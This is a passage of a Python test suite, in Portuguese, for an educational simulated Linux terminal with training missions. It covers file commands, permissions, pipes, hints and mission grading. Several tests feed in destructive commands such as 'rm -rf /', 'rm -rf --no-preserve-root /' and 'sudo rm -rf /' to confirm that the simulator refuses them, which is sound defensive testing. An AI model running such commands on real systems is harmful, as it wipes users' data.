        self.assertEqual(saida(s, "echo -x"), ["-x"])
        for linha in ("echo -n oi", "echo -e oi", "echo -ne oi"):
            self.assertIn("não suportada neste treino", saida(s, linha)[0])
        self.assertEqual(rodar(s, "echo a > f", "cat f"), ["a"])
        self.assertEqual(rodar(s, "echo b >> f", "cat f"), ["a", "b"])
        self.assertEqual(rodar(s, "echo c > f", "cat f"), ["c"])
        self.assertEqual(rodar(s, "echo d>f", "cat f"), ["d"])
        self.assertEqual(rodar(s, "> vazio", "cat vazio"), [])
        self.assertEqual(texto(s, "vazio"), "")

    def test_redirecionamento_de_comando_que_lista_a_si_mesmo_e_arquivo_que_se_apaga(self):
        s = sessao()
        rodar(s, "ls > l.txt")
        self.assertIn("l.txt", saida(s, "cat l.txt"))  # Como o bash: o arquivo nasce antes do ls rodar
        antes = texto(s, "documentos/lista.txt")
        self.assertEqual(saida(s, "sort documentos/lista.txt > documentos/lista.txt"), [])
        self.assertNotEqual(antes, "")
        self.assertEqual(texto(s, "documentos/lista.txt"), "")  # A armadilha clássica: o > esvazia antes do sort ler

    def test_redirecionamento_para_o_arquivo_que_o_proprio_comando_apaga(self):
        # Defeito achado pelo teste de sorteio: o > cria o arquivo, o rm apaga, e a gravação procurava um arquivo que já não existia
        s = sessao()
        self.assertEqual(saida(s, "rm novo > novo"), [])
        self.assertIsNone(no(s, "novo"))
        rodar(s, "mkdir d")
        self.assertEqual(saida(s, "rm -r d > d/x"), [])
        self.assertIsNone(no(s, "d"))
        self.assertEqual(saida(s, "cat leiame.txt | rm -f leiame.txt > leiame.txt"), [])
        self.assertIsNone(no(s, "leiame.txt"))
        self.assertEqual(problemas(s), [])

    def test_redirecionamento_erros(self):
        s = sessao()
        self.assertEqual(saida(s, "echo x > nada/f"), ["bash: nada/f: No such file or directory"])
        self.assertEqual(saida(s, "echo x > documentos"), ["bash: documentos: Is a directory"])
        self.assertEqual(saida(s, "echo x > leiame.txt/y"), ["bash: leiame.txt/y: Not a directory"])
        self.assertEqual(saida(s, "echo x > /x"), ["bash: /x: Permission denied"])
        self.assertEqual(saida(s, "echo x >> /home/x"), ["bash: /home/x: Permission denied"])
        rodar(s, "chmod 444 leiame.txt")
        antes = texto(s, "leiame.txt")
        self.assertEqual(saida(s, "echo x > leiame.txt"), ["bash: leiame.txt: Permission denied"])
        self.assertEqual(texto(s, "leiame.txt"), antes)
        self.assertEqual(saida(s, "echo oi > /home/aluno/novo"), [])
        self.assertEqual(rodar(s, "cat novo"), ["oi"])

    def test_mkdir_e_touch(self):
        s = sessao()
        rodar(s, "mkdir novo")
        self.assertIn("novo", saida(s, "ls"))
        self.assertEqual(saida(s, "mkdir novo"), ["mkdir: cannot create directory 'novo': File exists"])
        self.assertEqual(saida(s, "mkdir a/b/c"), ["mkdir: cannot create directory 'a/b/c': No such file or directory"])
        self.assertEqual(rodar(s, "mkdir -p a/b/c", "ls a/b"), ["c"])
        self.assertEqual(saida(s, "mkdir -p documentos"), [])
        self.assertEqual(saida(s, "mkdir leiame.txt"), ["mkdir: cannot create directory 'leiame.txt': File exists"])
        self.assertEqual(saida(s, "mkdir leiame.txt/x"), ["mkdir: cannot create directory 'leiame.txt/x': Not a directory"])
        self.assertEqual(saida(s, "mkdir /x"), ["mkdir: cannot create directory '/x': Permission denied"])
        self.assertEqual(saida(s, "mkdir")[0], "mkdir: missing operand")
        rodar(s, "touch x y")
        self.assertEqual((texto(s, "x"), texto(s, "y")), ("", ""))
        antes = texto(s, "documentos/lista.txt")
        rodar(s, "touch documentos/lista.txt")
        self.assertEqual(texto(s, "documentos/lista.txt"), antes)  # Quem já existe não é esvaziado
        self.assertEqual(saida(s, "touch nada/x"), ["touch: cannot touch 'nada/x': No such file or directory"])
        self.assertEqual(saida(s, "touch leiame.txt/x"), ["touch: cannot touch 'leiame.txt/x': Not a directory"])
        self.assertEqual(saida(s, "touch /x"), ["touch: cannot touch '/x': Permission denied"])
        self.assertEqual(saida(s, "touch")[0], "touch: missing file operand")

    def test_cp(self):
        s = sessao()
        rodar(s, "cp leiame.txt copia.txt")
        self.assertEqual(texto(s, "copia.txt"), texto(s, "leiame.txt"))
        rodar(s, "cp leiame.txt documentos")
        self.assertEqual(texto(s, "documentos/leiame.txt"), texto(s, "leiame.txt"))
        rodar(s, "cp projeto/config.ini velho.ini")
        self.assertEqual(no(s, "velho.ini").modo, 0o644)  # A cópia não herda a escrita do grupo (umask 022)
        self.assertEqual(saida(s, "cp documentos x"), ["cp: -r not specified; omitting directory 'documentos'"])
        rodar(s, "cp -r documentos x")
        self.assertEqual(saida(s, "ls x"), ["contatos.csv", "leiame.txt", "lista.txt", "notas.txt"])
        rodar(s, "cp -r documentos backup")
        self.assertEqual(saida(s, "ls backup/documentos"), ["contatos.csv", "leiame.txt", "lista.txt", "notas.txt"])
        rodar(s, "cp documentos/lista.txt documentos/notas.txt")
        self.assertEqual(texto(s, "documentos/notas.txt"), tl.LISTA)
        rodar(s, "chmod 600 documentos/notas.txt", "cp leiame.txt documentos/notas.txt")
        self.assertEqual((no(s, "documentos/notas.txt").modo, texto(s, "documentos/notas.txt")), (0o600, texto(s, "leiame.txt")))  # Só o texto muda

    def test_cp_erros(self):
        s = sessao()
        self.assertEqual(saida(s, "cp -r documentos documentos/sub"), ["cp: cannot copy a directory, 'documentos', into itself, 'documentos/sub'"])
        self.assertEqual(saida(s, "cp leiame.txt leiame.txt"), ["cp: 'leiame.txt' and 'leiame.txt' are the same file"])
        self.assertEqual(saida(s, "cp leiame.txt ."), ["cp: 'leiame.txt' and './leiame.txt' are the same file"])
        self.assertEqual(saida(s, "cp leiame.txt logs/app.log documentos/lista.txt"), ["cp: target 'documentos/lista.txt' is not a directory"])
        self.assertEqual(saida(s, "cp leiame.txt")[0], "cp: missing destination file operand after 'leiame.txt'")
        self.assertEqual(saida(s, "cp")[0], "cp: missing file operand")
        self.assertEqual(saida(s, "cp nada x"), ["cp: cannot stat 'nada': No such file or directory"])
        self.assertEqual(saida(s, "cp leiame.txt nada/x"), ["cp: cannot create regular file 'nada/x': No such file or directory"])
        self.assertEqual(saida(s, "cp leiame.txt logs/app.log/x"), ["cp: cannot create regular file 'logs/app.log/x': Not a directory"])
        self.assertEqual(saida(s, "cp -r documentos leiame.txt"), ["cp: cannot overwrite non-directory 'leiame.txt' with directory 'documentos'"])
        self.assertIn("opção '-x' não suportada", saida(s, "cp -x a b")[0])
        rodar(s, "chmod 000 leiame.txt")
        self.assertEqual(saida(s, "cp leiame.txt x"), ["cp: cannot open 'leiame.txt' for reading: Permission denied"])
        self.assertIsNone(no(s, "x"))
        rodar(s, "mkdir -p x/documentos/lista.txt")  # Uma pasta com o nome de um arquivo que a cópia precisa criar
        antes = retrato(s)
        self.assertIn("um arquivo e uma pasta com o mesmo nome", saida(s, "cp -r documentos x")[0])
        self.assertEqual(retrato(s), antes)

    def test_mv(self):
        s = sessao()
        rodar(s, "mv documentos/lista.txt compras.txt")
        self.assertEqual((texto(s, "compras.txt"), no(s, "documentos/lista.txt")), (tl.LISTA, None))
        rodar(s, "mv leiame.txt documentos")
        self.assertEqual((no(s, "leiame.txt"), no(s, "documentos/leiame.txt") is not None), (None, True))
        rodar(s, "mv documentos arquivos")
        self.assertEqual(saida(s, "ls arquivos"), ["contatos.csv", "leiame.txt", "notas.txt"])
        self.assertIsNone(no(s, "documentos"))
        rodar(s, "mv arquivos backup")
        self.assertEqual(saida(s, "ls backup/arquivos"), ["contatos.csv", "leiame.txt", "notas.txt"])
        rodar(s, "mv compras.txt .perfil")
        self.assertEqual(texto(s, ".perfil"), tl.LISTA)  # Sobrescreve arquivo, como o mv de verdade
        rodar(s, "mv logs/app.log logs/sistema.log projeto")
        self.assertEqual(sorted(l for l in saida(s, "ls projeto") if l.endswith(".log")), ["app.log", "sistema.log"])
        self.assertEqual(sorted(saida(s, "ls logs")), ["acesso.log"])

    def test_mv_erros_e_protecoes(self):
        s = sessao()
        antes = retrato(s)
        self.assertEqual(saida(s, "mv leiame.txt leiame.txt"), ["mv: 'leiame.txt' and 'leiame.txt' are the same file"])
        self.assertEqual(saida(s, "mv leiame.txt logs/app.log documentos/lista.txt"), ["mv: target 'documentos/lista.txt' is not a directory"])
        self.assertEqual(saida(s, "mv nada x"), ["mv: cannot stat 'nada': No such file or directory"])
        self.assertEqual(saida(s, "mv documentos documentos/sub"), ["mv: cannot move 'documentos' to a subdirectory of itself, 'documentos/sub'"])
        self.assertEqual(saida(s, "mv documentos leiame.txt"), ["mv: cannot overwrite non-directory 'leiame.txt' with directory 'documentos'"])
        self.assertEqual(saida(s, "mv leiame.txt nada/x"), ["mv: cannot move 'leiame.txt' to 'nada/x': No such file or directory"])
        self.assertEqual(saida(s, "mv leiame.txt /x"), ["mv: cannot move 'leiame.txt' to '/x': Permission denied"])
        self.assertEqual(saida(s, "mv leiame.txt")[0], "mv: missing destination file operand after 'leiame.txt'")
        for linha in ("mv / x", "mv /home x", "mv ~ x", "mv /home/aluno x"):
            self.assertIn("operação recusada neste treino", saida(s, linha)[0], linha)
        self.assertEqual(retrato(s), antes)
        rodar(s, "cp -r projeto/docs backup")
        antes = retrato(s)
        self.assertEqual(saida(s, "mv projeto/docs backup"), ["mv: cannot move 'projeto/docs' to 'backup/docs': Directory not empty"])
        self.assertEqual(retrato(s), antes)
        rodar(s, "cd projeto/temp")
        self.assertIn("pasta protegida ou a pasta em que você está", saida(s, "mv .. x")[0])  # Nem a pasta atual, nem as de cima dela
        self.assertIn("pasta protegida ou a pasta em que você está", saida(s, "mv ../../projeto x")[0])
        self.assertEqual(retrato(s), antes)

    def test_rm(self):
        s = sessao()
        rodar(s, "rm leiame.txt")
        self.assertIsNone(no(s, "leiame.txt"))
        self.assertEqual(saida(s, "rm documentos"), ["rm: cannot remove 'documentos': Is a directory"])
        self.assertEqual(saida(s, "rm nada"), ["rm: cannot remove 'nada': No such file or directory"])
        self.assertEqual(saida(s, "rm logs/app.log/x"), ["rm: cannot remove 'logs/app.log/x': Not a directory"])
        self.assertEqual((saida(s, "rm -f nada"), saida(s, "rm -f")), ([], []))
        self.assertEqual(saida(s, "rm")[0], "rm: missing operand")
        rodar(s, "rm -r projeto/antigo")
        self.assertEqual([p for p in s.fs if "antigo" in p], [])
        self.assertNotIn("antigo", " ".join(saida(s, "find projeto")))  # A pasta inteira saiu, não só o nome dela
        self.assertIsNotNone(no(s, "projeto/docs/guia.txt"))
        self.assertIn("opção '-d' não suportada", saida(s, "rm -d x")[0])

    def test_rm_nao_apaga_o_vizinho_de_nome_parecido(self):
        s = sessao()
        rodar(s, "mkdir doc", "touch doc/a", "rm -r doc")
        self.assertIsNone(no(s, "doc"))
        self.assertEqual(saida(s, "ls documentos"), ["contatos.csv", "lista.txt", "notas.txt"])  # documentos começa com 'doc' e continua inteiro
        rodar(s, "touch projeto/temp/c", "rm projeto/temp/c")
        self.assertIsNotNone(no(s, "projeto/temp/cache1.tmp"))

    def test_rm_recusa_o_que_destruiria_o_treino(self):
        s = sessao()
        antes = retrato(s)
        for linha in ("rm -rf /", "rm -rf /*", "rm -r /home", "rm -rf ~", "rm -rf /home/aluno", "rm -rf ~/..", "rm -rf ../..", "rm -rf --no-preserve-root /"):
            resposta = "\n".join(saida(s, linha))
            self.assertTrue("operação recusada neste treino" in resposta or "refusing to remove" in resposta or "não suportada" in resposta, (linha, resposta))
        self.assertEqual(retrato(s), antes)
        self.assertIn("refusing to remove '.' or '..'", saida(s, "rm -r .")[0])
        self.assertIn("refusing to remove '.' or '..'", saida(s, "rm -r ./.")[0])
        self.assertEqual(saida(s, "rm ~"), ["rm: cannot remove '/home/aluno': Is a directory"])
        self.assertEqual(retrato(s), antes)
        rodar(s, "cd projeto/temp")
        for linha in ("rm -r ../temp", "rm -r ~/projeto/temp", "rm -r ~/projeto", "rm -r ."):
            resposta = "\n".join(saida(s, linha))
            self.assertTrue("a pasta em que você está" in resposta or "refusing" in resposta, (linha, resposta))
        self.assertEqual(retrato(s), antes)

    def test_rm_rf_estrela_so_apaga_a_casa_de_mentira_e_o_recomecar_resolve(self):
        s = sessao()
        rodar(s, "rm -rf *")
        self.assertEqual(saida(s, "ls"), [])
        self.assertEqual(saida(s, "ls -a"), [".", "..", ".perfil"])  # O * não pega os escondidos
        self.assertEqual(sorted(s.fs), ["/", "/home", CASA, CASA + "/.perfil"])
        s.recomecar()
        self.assertEqual(retrato(s), retrato(sessao()))

    def test_rm_sem_permissao_de_escrita_na_pasta(self):
        s = sessao()
        rodar(s, "chmod 555 documentos")
        self.assertEqual(saida(s, "rm documentos/lista.txt"), ["rm: cannot remove 'documentos/lista.txt': Permission denied"])
        self.assertIsNotNone(no(s, "documentos/lista.txt"))
        self.assertEqual(saida(s, "touch documentos/novo"), ["touch: cannot touch 'documentos/novo': Permission denied"])
        self.assertEqual(saida(s, "mkdir documentos/d"), ["mkdir: cannot create directory 'documentos/d': Permission denied"])
        self.assertEqual(saida(s, "echo x > documentos/n"), ["bash: documentos/n: Permission denied"])

    def test_chmod_em_numero(self):
        s = sessao()
        for modo, esperado in (("755", 0o755), ("000", 0), ("777", 0o777), ("644", 0o644), ("600", 0o600)):
            rodar(s, f"chmod {modo} scripts/backup.sh")
            self.assertEqual(no(s, "scripts/backup.sh").modo, esperado, modo)
        self.assertEqual(rodar(s, "chmod 755 scripts/backup.sh", "ls -l scripts/backup.sh")[0].split()[0], "-rwxr-xr-x")
        rodar(s, "chmod 755 scripts/*.sh")
        self.assertEqual((no(s, "scripts/backup.sh").modo, no(s, "scripts/limpar.sh").modo), (0o755, 0o755))
        rodar(s, "chmod 750 documentos")
        self.assertEqual(saida(s, "ls -l")[2].split()[0], "drwxr-x---")

    def test_chmod_em_letras(self):
        s = sessao()
        casos = (("+x", 0o755), ("u+x", 0o744), ("g+w", 0o664), ("o-r", 0o640), ("a+x", 0o755), ("a=r", 0o444), ("go-rwx", 0o600), ("u=rwx,go=rx", 0o755),
                 ("ug+x", 0o754), ("=rw", 0o644), ("+w", 0o644), ("-x", 0o644), ("u-w,g+w", 0o464), ("g=rw", 0o664), ("+rx", 0o755), ("a-r", 0o200))
        for texto_do_modo, esperado in casos:
            rodar(s, "chmod 644 leiame.txt", f"chmod {texto_do_modo} leiame.txt")
            self.assertEqual(no(s, "leiame.txt").modo, esperado, texto_do_modo)
        rodar(s, "chmod 755 leiame.txt", "chmod -x leiame.txt")
        self.assertEqual(no(s, "leiame.txt").modo, 0o644)

    def test_chmod_erros(self):
        s = sessao()
        antes = retrato(s)
        for modo in ("888", "77", "7777", "0755", "u+q", "abc", "u", "u=rwxx,", ",u+x"):
            self.assertEqual(saida(s, f"chmod {modo} leiame.txt")[0], f"chmod: invalid mode: '{modo}'", modo)
        self.assertEqual(saida(s, "chmod 755")[0], "chmod: missing operand after '755'")
        self.assertEqual(saida(s, "chmod")[0], "chmod: missing operand")
        self.assertEqual(saida(s, "chmod 755 nada"), ["chmod: cannot access 'nada': No such file or directory"])
        self.assertEqual(saida(s, "chmod 700 /"), ["chmod: changing permissions of '/': Operation not permitted"])
        self.assertEqual(saida(s, "chmod 700 /home"), ["chmod: changing permissions of '/home': Operation not permitted"])
        self.assertIn("opção '-R' não suportada", saida(s, "chmod -R 755 documentos")[0])
        self.assertEqual(retrato(s), antes)

    def test_permissoes_valem_para_ler_escrever_e_entrar(self):
        s = sessao()
        rodar(s, "chmod 000 documentos/notas.txt")
        self.assertEqual(saida(s, "cat documentos/notas.txt"), ["cat: documentos/notas.txt: Permission denied"])
        self.assertEqual(saida(s, "grep Reuniao documentos/notas.txt"), ["grep: documentos/notas.txt: Permission denied"])
        rodar(s, "chmod 400 documentos/notas.txt")
        self.assertEqual(len(saida(s, "cat documentos/notas.txt")), 8)
        self.assertEqual(saida(s, "echo x >> documentos/notas.txt"), ["bash: documentos/notas.txt: Permission denied"])
        rodar(s, "chmod 000 documentos")
        self.assertEqual(saida(s, "ls documentos"), ["ls: cannot open directory 'documentos': Permission denied"])
        self.assertEqual(saida(s, "cd documentos"), ["bash: cd: documentos: Permission denied"])
        rodar(s, "chmod 755 documentos")
        self.assertEqual(rodar(s, "cd documentos", "pwd"), [CASA + "/documentos"])

    def test_executar_script_so_mostra_a_permissao_e_nunca_roda(self):
        s = sessao()
        self.assertEqual(saida(s, "./scripts/backup.sh"), ["bash: ./scripts/backup.sh: Permission denied"])
        rodar(s, "chmod +x scripts/backup.sh")
        resposta = saida(s, "./scripts/backup.sh")
        self.assertEqual(len(resposta), 1)
        self.assertIn("nunca executa programas", resposta[0])
        self.assertIsNone(no(s, "backup/documentos"))  # O script copiaria a pasta: aqui nada aconteceu
        self.assertEqual(saida(s, "./nada"), ["bash: ./nada: No such file or directory"])
        self.assertEqual(saida(s, "./documentos"), ["bash: ./documentos: Is a directory"])
        self.assertTrue(saida(s, "scripts/backup.sh")[0].startswith("(treino)"))

    def test_sort_uniq_e_cut(self):
        s = sessao()
        self.assertEqual(saida(s, "sort documentos/lista.txt"), sorted(LISTA))
        self.assertEqual(saida(s, "sort -r documentos/lista.txt"), sorted(LISTA, reverse=True))
        rodar(s, "echo 10 > n", "echo 9 >> n", "echo 100 >> n")
        self.assertEqual(saida(s, "sort n"), ["10", "100", "9"])
        self.assertEqual(saida(s, "sort -n n"), ["9", "10", "100"])
        self.assertEqual(saida(s, "sort -rn n"), ["100", "10", "9"])
        rodar(s, "echo b > u", "echo a >> u", "echo b >> u", "echo a >> u")
        self.assertEqual(saida(s, "uniq u"), ["b", "a", "b", "a"])  # Só junta as vizinhas
        self.assertEqual(saida(s, "sort u | uniq"), ["a", "b"])
        self.assertEqual(saida(s, "sort u | uniq -c"), ["      2 a", "      2 b"])
        self.assertEqual(saida(s, "uniq u u"), ["uniq: o treino aceita só um arquivo de entrada (sem arquivo de saída)"])
        self.assertEqual(saida(s, "cut -d, -f1 documentos/contatos.csv")[:3], ["nome", "Lia Teste", "Beto Modelo"])
        self.assertEqual(saida(s, "cut -d, -f1,3 documentos/contatos.csv")[:2], ["nome,ramal", "Lia Teste,201"])
        self.assertEqual(saida(s, "cut -d, -f2- documentos/contatos.csv")[1], "Suporte,201")
        self.assertEqual(saida(s, "cut -d, -f-2 documentos/contatos.csv")[1], "Lia Teste,Suporte")
        self.assertEqual(saida(s, "cut -d ',' -f 2 documentos/contatos.csv")[1], "Suporte")
        self.assertEqual(saida(s, "cut -f1 leiame.txt"), tl._linhas(tl._ARQUIVOS["leiame.txt"]))  # Sem o separador (tab), a linha vai inteira
        self.assertEqual(saida(s, "cut -d, documentos/contatos.csv")[0], "cut: you must specify a list of bytes, characters, or fields")
        self.assertEqual(saida(s, "cut -d,, -f1 documentos/contatos.csv")[0], "cut: the delimiter must be a single character")
        self.assertEqual(saida(s, "cut -d, -f0 documentos/contatos.csv")[0], "cut: fields are numbered from 1")
        self.assertEqual(saida(s, "cut -d, -fa documentos/contatos.csv"), ["cut: invalid field value 'a'"])
        self.assertIn("opção '-c' não suportada", saida(s, "cut -c1-3 leiame.txt")[0])
        self.assertIn("não espera por digitação", saida(s, "sort")[0])

    def test_ranking_dos_ips_nao_tem_empate_e_so_usa_enderecos_de_documentacao(self):
        contagens = [int(l.split()[0]) for l in tl.RANKING_DE_IPS]
        self.assertEqual(contagens, sorted(contagens, reverse=True))
        self.assertEqual(len(set(contagens)), len(contagens))
        self.assertEqual(sum(contagens), len(tl._linhas(tl.ACESSO_LOG)))
        for l in tl.RANKING_DE_IPS:
            self.assertRegex(l.split()[1], r"^(192\.0\.2|198\.51\.100|203\.0\.113)\.\d{1,3}$")

    def test_find(self):
        s = sessao()
        self.assertEqual(saida(s, "find projeto -name '*.txt'"), ["projeto/antigo/v1.txt", "projeto/antigo/v2.txt", "projeto/docs/guia.txt", "projeto/temp/anotacoes.txt"])
        self.assertEqual(saida(s, "find projeto -type d"), ["projeto", "projeto/antigo", "projeto/docs", "projeto/src", "projeto/temp"])
        self.assertEqual(saida(s, "find projeto -type f -name '*.tmp'"), ["projeto/temp/cache1.tmp", "projeto/temp/cache2.tmp", "projeto/temp/rascunho.tmp"])
        self.assertEqual(saida(s, "find . -name 'lista*'"), ["./documentos/lista.txt"])
        self.assertEqual(saida(s, "find / -name aluno"), ["/home/aluno"])
        self.assertEqual(saida(s, "find ~/documentos -name 'n*'"), ["/home/aluno/documentos/notas.txt"])
        self.assertEqual(saida(s, "find documentos")[0], "documentos")
        self.assertEqual(saida(s, "find nada"), ["find: 'nada': No such file or directory"])
        self.assertEqual(saida(s, "find -name"), ["find: missing argument to `-name'"])
        self.assertEqual(saida(s, "find . -type x"), ["find: Unknown argument to -type: x"])
        self.assertIn("só -name e -type", saida(s, "find . -delete")[0])
        self.assertIn("paths must precede expression", saida(s, "find . -name a b")[0])
        self.assertIsNotNone(no(s, "leiame.txt"))  # O -delete não existe: nada foi apagado
        self.assertEqual(len(saida(s, "find")), len([p for p in s.fs if p.startswith(CASA)]))  # Sem argumentos: a pasta atual inteira

    def test_asterisco_so_vale_no_ultimo_pedaco_e_so_quando_solto(self):
        s = sessao()
        self.assertEqual(saida(s, "ls logs/*.log"), ["logs/acesso.log", "logs/app.log", "logs/sistema.log"])
        self.assertEqual(saida(s, "echo logs/*.log"), ["logs/acesso.log logs/app.log logs/sistema.log"])
        self.assertEqual(saida(s, "echo 'logs/*.log'"), ["logs/*.log"])
        self.assertEqual(saida(s, "echo logs/*.nada"), ["logs/*.nada"])  # Sem nenhum igual, o texto fica como está
        self.assertEqual(saida(s, "echo */a*"), ["bash: o curinga (*) só vale no último pedaço do caminho neste treino (ex.: logs/*.log)"])
        self.assertEqual(saida(s, "echo .p*"), [".perfil"])
        self.assertEqual(saida(s, "echo /h*"), ["/home"])
        self.assertEqual(saida(s, "echo a?c [ab]"), ["a?c [ab]"])  # ? e [ ] não são curingas aqui

    def test_comandos_que_o_treino_nao_conhece(self):
        s = sessao()
        antes = retrato(s)
        for nome in DESCONHECIDOS:
            self.assertEqual(saida(s, f"{nome} -x algo"), [f"comando não suportado neste treino: {nome}. Digite ajuda"], nome)
        self.assertEqual(saida(s, "LS"), ["comando não suportado neste treino: LS. Digite ajuda"])  # O Linux separa maiúscula de minúscula
        self.assertEqual(saida(s, "/bin/ls"), ["comando não suportado neste treino: /bin/ls. Digite ajuda"])
        self.assertEqual(retrato(s), antes)

    def test_sudo_explica_que_o_treino_nao_usa(self):
        s = sessao()
        antes = retrato(s)
        resposta = saida(s, "sudo rm -rf /")
        self.assertEqual(len(resposta), 1)
        self.assertIn("este treino não usa sudo", resposta[0])
        self.assertEqual(retrato(s), antes)

    def test_pipe_leva_a_saida_de_um_comando_para_o_proximo(self):
        s = sessao()
        self.assertEqual(saida(s, "cat logs/app.log | grep ERROR | wc -l"), ["5"])
        self.assertEqual(saida(s, "ls logs | head -n 1"), ["acesso.log"])
        self.assertEqual(saida(s, "ls | wc -l"), ["6"])
        self.assertEqual(saida(s, "cat documentos/lista.txt | sort | head -n 2"), ["abacaxi", "banana"])
        self.assertEqual(saida(s, "grep ERROR logs/app.log | cut -d' ' -f3 | sort | uniq -c"), ["      5 ERROR"])
        self.assertEqual(saida(s, "nada | wc -l")[0], "comando não suportado neste treino: nada. Digite ajuda")  # O erro aparece e o resto do pipe segue
        self.assertEqual(saida(s, "cat nada | wc -l")[-1], "0")

    def test_ajuda_lista_todos_os_comandos(self):
        s = sessao()
        resposta = saida(s, "ajuda")
        self.assertEqual(resposta, tl.texto_de_ajuda().rstrip("\n").split("\n"))
        ajuda = "\n".join(resposta)
        for comando in tl.COMANDOS:
            self.assertIn(comando, ajuda, comando)
        for esperado in ("sudo", "300 letras", "200 linhas", "500 arquivos", "8000 letras"):
            self.assertIn(esperado, ajuda)


class TestMissoes(SemBanco):
    def test_vinte_missoes_em_quatro_niveis(self):
        self.assertEqual(len(tl.MISSOES), 20)
        ids = [m.id for m in tl.MISSOES]
        self.assertEqual(len(set(ids)), 20)
        for m in tl.MISSOES:
            self.assertRegex(m.id, r"^[a-z0-9_]+$")
            self.assertIn(m.nivel, (1, 2, 3, 4))
        niveis = [m.nivel for m in tl.MISSOES]
        self.assertEqual(niveis, sorted(niveis))  # A ordem da lista é a ordem de dificuldade
        self.assertEqual(set(niveis), {1, 2, 3, 4})
        self.assertEqual(set(tl.NOMES_DOS_NIVEIS), {1, 2, 3, 4})
        self.assertTrue(all(sum(n == k for n in niveis) >= 3 for k in (1, 2, 3, 4)))

    def test_cada_missao_tem_historia_objetivo_tres_dicas_e_solucao(self):
        def frases(t):
            return len(re.findall(r"[.!?](?:\s|$)", t))
        for m in tl.MISSOES:
            with self.subTest(missao=m.id):
                self.assertTrue(m.titulo.strip())
                self.assertIn(frases(m.historia), (2, 3))
                self.assertEqual(frases(m.objetivo), 1)
                self.assertEqual(len(m.dicas), tl.MAX_DICAS)
                self.assertEqual(len(set(m.dicas)), 3)
                self.assertTrue(all(d.strip() for d in m.dicas))
                self.assertTrue(m.solucoes and all(isinstance(sol, tuple) and sol and all(0 < len(l) <= tl.LIMITE_LINHA for l in sol) for sol in m.solucoes))
                self.assertTrue(callable(m.confere))

    def test_as_dicas_vao_ficando_mais_claras_e_a_ultima_quase_entrega_a_resposta(self):
        for m in tl.MISSOES:
            with self.subTest(missao=m.id):
                primeira = m.solucoes[0][0]
                self.assertIn(primeira, m.dicas[2])
                self.assertNotIn(primeira, m.dicas[0])
                self.assertNotIn(primeira, m.dicas[1])

    def test_nenhuma_missao_comeca_resolvida(self):
        for m in tl.MISSOES:
            ok, mensagem = sessao(m.id).conferir()
            self.assertFalse(ok, m.id)
            self.assertNotEqual(mensagem, "Missão cumprida!", m.id)

    def test_cada_solucao_resolve_a_missao(self):
        for m in tl.MISSOES:
            for numero, solucao in enumerate(m.solucoes):
                with self.subTest(missao=m.id, solucao=numero):
                    s = resolver(m.id, *solucao)
                    self.assertEqual(s.conferir(), (True, "Missão cumprida!"), s.conferir())
                    self.assertEqual(problemas(s), [])

    def test_a_solucao_so_vale_depois_de_digitada(self):
        s = sessao("copiar")
        self.assertEqual(s.solucao(), ["cp documentos/notas.txt backup"])
        self.assertFalse(s.conferir()[0])  # Ver a solução não resolve: tem que digitar
        self.assertEqual(s.solucao(), list(tl.missao("copiar").solucoes[0]))

    def test_jeitos_errados_que_parecem_certos_sao_recusados(self):
        self.assertEqual(set(ERRADAS), {m.id for m in tl.MISSOES})  # Cada missão tem os seus jeitos errados
        for missao_id, tentativas in ERRADAS.items():
            for linhas in tentativas:
                with self.subTest(missao=missao_id, linhas=linhas):
                    s = resolver(missao_id, *linhas)
                    ok, mensagem = s.conferir()
                    self.assertFalse(ok, f"{missao_id}: {linhas} passou")
                    self.assertTrue(mensagem and mensagem != "Missão cumprida!")

    def test_outros_jeitos_certos_passam(self):
        self.assertEqual(set(CERTAS), {m.id for m in tl.MISSOES})
        for missao_id, tentativas in CERTAS.items():
            for linhas in tentativas:
                with self.subTest(missao=missao_id, linhas=linhas):
                    s = resolver(missao_id, *linhas)
                    self.assertEqual(s.conferir(), (True, "Missão cumprida!"), f"{missao_id}: {linhas}")

    def test_a_mensagem_do_que_falta_nao_entrega_a_solucao(self):
        for missao_id, tentativas in ERRADAS.items():
            solucao = tl.missao(missao_id).solucoes[0][0]
            for linhas in tentativas:
                mensagem = resolver(missao_id, *linhas).conferir()[1]
                self.assertNotIn(solucao, mensagem, (missao_id, linhas))

    def test_comando_com_erro_no_meio_nao_resolve_nem_derruba(self):
        for m in tl.MISSOES:
            s = sessao(m.id)
            for linha in ("ls --nada", "cat", "rm", "cd /nada", "grep", "chmod", "sudo x", "echo $HOME"):
                s.executar(linha)
            self.assertFalse(s.conferir()[0], m.id)
            self.assertEqual(problemas(s), [])

    def test_missao_e_proxima(self):
        self.assertEqual(tl.missao("copiar").id, "copiar")
        self.assertEqual(tl.proxima("onde_estou").id, "listar")
        self.assertEqual(tl.proxima("copiar").id, "mover")
        self.assertIsNone(tl.proxima(tl.MISSOES[-1].id))
        for ruim in ("nada", "", None, 5, ["copiar"], b"copiar", "COPIAR", "copiar "):
            with self.assertRaises(ValueError):
                tl.missao(ruim)
            with self.assertRaises(ValueError):
                tl.proxima(ruim)
            with self.assertRaises(ValueError):
                tl.Sessao(ruim)

    def test_o_sistema_de_mentira_do_comeco(self):
        fs = tl._sistema_novo()
        self.assertTrue(20 <= len(fs) <= 60)
        self.assertEqual((fs["/"].dono, fs["/home"].dono, fs[CASA].dono), ("root", "root", "aluno"))
        arquivos = {p: n.modo for p, n in fs.items() if not n.pasta}
        self.assertEqual({p: m for p, m in arquivos.items() if m != 0o644}, {CASA + "/projeto/config.ini": 0o664})
        self.assertTrue(all(n.modo == 0o755 for n in fs.values() if n.pasta))
        self.assertEqual(fs[CASA + "/projeto/config.ini"].modo, 0o664)
        self.assertEqual(len(tl.ERROS), 5)
        self.assertEqual(len([l for l in tl._linhas(tl.APP_LOG) if " WARN " in l]), 3)
        self.assertEqual({tl._nome(p) for p in fs if tl._pai(p) == CASA}, {"backup", "documentos", "leiame.txt", "logs", "projeto", "scripts", ".perfil"})
        self.assertEqual(fs[CASA + "/backup"].pasta, True)
        self.assertEqual(tl._filhos(fs, CASA + "/backup"), [])

    def test_o_sistema_de_base_nunca_muda(self):
        antes = {p: (n.pasta, n.texto, n.modo, n.dono) for p, n in tl._BASE.items()}
        for m in tl.MISSOES:
            for solucao in m.solucoes:
                resolver(m.id, *solucao, "rm -rf *", "chmod 000 .perfil")
        self.assertEqual({p: (n.pasta, n.texto, n.modo, n.dono) for p, n in tl._BASE.items()}, antes)
        self.assertEqual(retrato(sessao()), antes)


class TestEstrelas(SemBanco):
    def test_estrelas_pela_ajuda_usada(self):
        s = sessao("copiar")
        self.assertEqual(s.estrelas(), 3)
